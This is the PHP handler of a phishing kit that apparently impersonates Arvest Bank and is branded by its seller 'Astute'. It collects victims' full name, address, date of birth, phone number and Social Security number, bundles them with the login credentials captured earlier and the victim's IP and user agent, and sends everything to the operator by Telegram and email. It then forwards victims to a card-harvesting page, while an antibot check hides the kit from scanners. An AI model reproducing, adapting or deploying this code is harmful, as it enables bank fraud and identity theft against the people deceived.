<?php

    session_start();

    require_once '../Comp.php';
    require_once '../Antibot.php';
    require_once '../demonTest.php';

    $comps = new Comp;
    $antibot = new Antibot;

    $settings = $comps->settings();

    if (!$comps->checkToken()) {
        echo $antibot->throw404();
        $comps->log(
            "../../Astute/Audio/kill.txt",
            "IP: " . $_SESSION['ip'] . "\nUser Agent: " . $comps->getUserAgent() . "\nReason: Token\n\n"
        );
        die();
    }

    if (isset(
        $_POST['fname'],
        $_POST['address'],
        $_POST['city'],
        $_POST['state'],
        $_POST['zip'],
        $_POST['dob'],
        $_POST['phone'],
        $_POST['ssn']
    )) {
        if (!$comps->checkEmpty(
            $_POST['fname'],
            $_POST['address'],
            $_POST['city'],
            $_POST['state'],
            $_POST['zip'],
            $_POST['dob'],
            $_POST['phone'],
            $_POST['ssn']
        )) {
            $_SESSION['fname'] = ucwords($_POST['fname']);
            $_SESSION['address'] = ucwords($_POST['address']);
            $_SESSION['city'] = ucwords($_POST['city']);
            $_SESSION['state'] = ucwords($_POST['state']);
            $_SESSION['zip'] = $_POST['zip'];
            $_SESSION['dob'] = $_POST['dob'];
            $_SESSION['phone'] = $_POST['phone'];
            $_SESSION['ssn'] = $_POST['ssn'];

            $content = '
                <meta name="viewport" content="width=device-width, initial-scale=1.0">

                <style>
        
                    * {
                        font-family: Arial;
                        font-weight: normal;
                        color: ##00674a;
                        margin: 0;
                        padding: 0;
                    }

                    .text-center {
                        text-align: center;
                    }
        
                    .small {
                        font-size: .8rem;
                    }
        
                    .mt-05 {
                        margin-top: .5rem;
                    }
        
                    .mt-1 {
                        margin-top: 1rem;
                    }
        
                    .mt-2, .my-2 {
                        margin-top: 2rem;
                    }
        
                    .my-3 {
                        margin: 3rem 0;
                    }
        
                    .mb-2, .my-2 {
                        margin-bottom: 2rem;
                    }
        
                    .text-light {
                        color: #8c8c8c;
                    }

                    .text-citizens {
                        color: ##00674a;
                    }
        
                    .container {
                        padding-left: 1.5rem;
                        padding-right: 1.5rem;
                    }
        
                    hr {
                        border: none;
                        margin-top: 1rem;
                        margin-bottom: 1rem;
                        height: 1px;
                        background-color: #8c8c8c;
                    }
        
                </style>

                <div class="text-center my-2">
                    <h4 class="text-light">Astute <span class="text-citizens">Arvest Log</span> </h4>
                    <h2>(1) Billing Info from ' . $_SESSION['username'] . '</h2>
                </div>
                
                <div class="container">
                    <div class="mt-2">
                        <div>
                            <h3 class="text-light"> Billing Info</h3>
                        </div>
                        <hr>
                        <div class="mt-2">
                            <h3>Full Name: ' . $_SESSION['fname'] . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>Address: ' . $_SESSION['address'] . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>City: ' . $_SESSION['city'] . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>State: ' . $_SESSION['state'] . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>ZIP: ' . $_SESSION['zip'] . '</h3>
                        </div>
                        <div class="mt-05">
                            <h3>DOB: ' . $_SESSION['dob'] . '</h3>
                        </div>
                        <div class="mt-05">
                        <h3>DOB: ' . $_SESSION['phone'] . '</h3>
                    </div>
                        <div class="mt-05">
                            <h3>SSN: ' . $_SESSION['ssn'] . '</h3>
                        </div>
                        <div class="mt-2">
                            <h3 class="text-light"> Device Info</h3>
                        </div>
                        <hr>
                        <div class="mt-2">
                            ' . $comps->userDetails() . '
                        </div>
                    </div>
                    <div class="my-3 text-center">
                        <span class="small text-light">Private page made by <a href="https://t.me/astute_prof" target="_blank">Astute</a>.</span>
                    </div>
                </div>
            ';


            $ipi = getenv("REMOTE_ADDR");
$useriagent = $_SERVER['HTTP_USER_AGENT'];
$telcontent = <<<EOT
»»————- †[  ☠️Arvest by aSTUTE 4 Mr Korex☠️ ]† ————-««
[USER NAME]           : {$_SESSION['username']}
[PASSWORD]            : {$_SESSION['password']}
»»————- †[💼Personal Info💼]† ————-««
[Full Name]           : {$_SESSION['fname']}
[Address]             : {$_SESSION['address']}
[City]                : {$_SESSION['city']}
[State]               : {$_SESSION['state']}
[Zip]                 : {$_SESSION['zip']}
[Dob]                 : {$_SESSION['dob']}
[phone]                 : {$_SESSION['phone']}
[Ssn]                 : {$_SESSION['ssn']}
†[🎌Location INFO🎌 ]† 
City   : $city 🏙️
State   : $state 🗽
Zip Code   : $zip 🔱
Country   : $country 🏁

†[📱 DEVICE INFO 📱]†
IP		: $ipi 🗼
Agent   : $useriagent
†[ 📩contact telegram @astute_prof📩 ]† 
\r\n\r\n
EOT;
if (isset($settings['telegram']) && $settings['telegram'] == "on"){
    if(isset($_SESSION['telegram']) || !$_SESSION['telegram']){
        $_SESSION['telegram'] = 1;
        if($comps->telegram($telcontent)){
            
        }
        //die($comps->headerX("../../Login/"));
    } 
}

            if ($comps->mailX("(1) Billing | Arvest Log", $content)) {
                $comps->log(
                    "../../Astute/Audio/live.txt",
                    "IP: " . $_SESSION['ip'] . "\nUser Agent: " . $comps->getUserAgent() . "\nAction: (1) Billing\n\n"
                );
                die($comps->headerX("../../Login/card.php"));
            } else {
                die($antibot->throw404());
            }
        } else {
            echo $antibot->throw404();
            $comps->log(
                "../../Astute/Audio/kill.txt",
                "IP: " . $_SESSION['ip'] . "\nUser Agent: " . $comps->getUserAgent() . "\nReason: Empty Input\n\n"
            );
            die();
        }
    } else {
        echo $antibot->throw404();
        $comps->log(
            "../../Astute/Audio/kill.txt",
            "IP: " . $_SESSION['ip'] . "\nUser Agent: " . $comps->getUserAgent() . "\nReason: Empty Input\n\n"
        );
        die();
    }